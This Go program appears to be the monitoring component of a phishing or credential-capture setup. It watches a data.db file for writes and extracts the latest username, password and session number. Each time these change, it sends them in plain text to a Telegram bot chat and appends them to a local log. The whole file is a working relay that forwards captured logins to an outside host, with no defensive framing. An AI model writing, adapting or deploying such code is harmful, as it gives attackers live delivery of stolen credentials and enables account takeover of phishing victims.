package main

import (
	"bufio"
	"encoding/json"
	"fmt"
	"log"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"regexp"

	"github.com/fsnotify/fsnotify"
)

// ✅ Account now includes password
type Account struct {
	Username string `json:"username"`
	Password string `json:"password"`
}

// ✅ Config for Telegram
type Config struct {
	TelegramToken string `json:"telegram_token"`
	TelegramChat  string `json:"telegram_chat"`
}

var (
	fileToWatch = "/root/.tsst/data.db"
	logFile     = "user_log.txt"

	telegramToken string
	telegramChat  string
)

func main() {
	// ✅ Load Telegram config
	cfg, err := loadConfig("/root/monitor/config.json")
	if err != nil {
		log.Fatalf("❌ Failed to load config: %v", err)
	}
	telegramToken = cfg.TelegramToken
	telegramChat = cfg.TelegramChat

	if _, err := os.Stat(fileToWatch); os.IsNotExist(err) {
		log.Fatalf("❌ File does not exist: %s", fileToWatch)
	}

	watcher, err := fsnotify.NewWatcher()
	if err != nil {
		log.Fatal(err)
	}
	defer watcher.Close()

	err = watcher.Add(fileToWatch)
	if err != nil {
		log.Fatal(err)
	}

	fmt.Println("✅ Monitoring:", fileToWatch)
	fmt.Println("🛑 Press CTRL + C to stop")

	stop := make(chan os.Signal, 1)
	signal.Notify(stop, os.Interrupt)

	lastUsername, lastPassword, lastSession := extractLatestData(fileToWatch)

	go func() {
		for {
			select {
			case event := <-watcher.Events:
				if event.Op&fsnotify.Write == fsnotify.Write {
					username, password, session := extractLatestData(fileToWatch)

					if username != "" && (username != lastUsername || password != lastPassword || session != lastSession) {
						msg := fmt.Sprintf(
							"✅ New Update\n👤 Username: %s\n🔑 Password: %s\n📊 Session: %s",
							username, password, session,
						)

						fmt.Println(msg)

						sendTelegram(msg)
						writeLog(username, password, session)

						lastUsername = username
						lastPassword = password
						lastSession = session
					}
				}

			case err := <-watcher.Errors:
				fmt.Println("⚠️ Watcher error:", err)
			}
		}
	}()

	<-stop
	fmt.Println("\n✅ Monitor stopped.")
}

// ✅ Load config from JSON file
func loadConfig(path string) (*Config, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()

	var cfg Config
	decoder := json.NewDecoder(f)
	if err := decoder.Decode(&cfg); err != nil {
		return nil, err
	}
	return &cfg, nil
}

// ✅ Extract username + password + session
func extractLatestData(fileName string) (string, string, string) {
	file, err := os.Open(fileName)
	if err != nil {
		return "", "", ""
	}
	defer file.Close()

	scanner := bufio.NewScanner(file)
	var lastUsername, lastPassword, lastSession string

	jsonRegex := regexp.MustCompile(`\{.*\}`)
	sessionRegex := regexp.MustCompile(`sessions:(\d+)`)

	for scanner.Scan() {
		line := scanner.Text()

		if m := sessionRegex.FindStringSubmatch(line); len(m) == 2 {
			lastSession = m[1]
		}

		if jsonRegex.MatchString(line) {
			var acc Account
			if err := json.Unmarshal([]byte(line), &acc); err == nil {
				if acc.Username != "" {
					lastUsername = acc.Username
					lastPassword = acc.Password
				}
			}
		}
	}

	return lastUsername, lastPassword, lastSession
}

// ✅ Send to Telegram
func sendTelegram(message string) {
	apiURL := fmt.Sprintf("https://api.telegram.org/bot%s/sendMessage", telegramToken)

	data := url.Values{}
	data.Set("chat_id", telegramChat)
	data.Set("text", message)

	_, err := http.PostForm(apiURL, data)
	if err != nil {
		fmt.Println("⚠️ Telegram error:", err)
	}
}

// ✅ Log to file
func writeLog(username, password, session string) {
	f, err := os.OpenFile(logFile, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	line := fmt.Sprintf("Username: %s | Password: %s | Session: %s\n", username, password, session)
	f.WriteString(line)
}